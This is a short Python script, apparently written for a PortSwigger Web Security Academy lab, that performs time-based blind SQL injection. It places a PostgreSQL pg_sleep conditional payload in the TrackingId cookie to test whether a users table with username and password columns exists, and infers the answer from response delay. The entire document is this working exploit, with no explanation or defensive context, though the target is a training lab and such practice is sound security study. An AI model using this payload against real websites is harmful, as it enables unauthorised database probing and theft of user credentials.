import requests
import time

url = "https://0aae001903f5c7ae8002c6d700f8009e.web-security-academy.net/"
trackingId = "Eodgjsfscw8dtubC"
session = "fPOpQKZj1ttBzKEdCRZ49Whg2N3A52YR"

payload = f"""{trackingId}'||(SELECT CASE WHEN EXISTS(SELECT username,password FROM users) THEN pg_sleep(5) ELSE pg_sleep(0) END)||'"""
cookies = {
    "TrackingId": payload,
    "session": session
}
start = time.time()
response = requests.get(url, cookies=cookies)
endTime = time.time() - start
if endTime > 5:
    print("TRUE")
else:
    print("FALSE")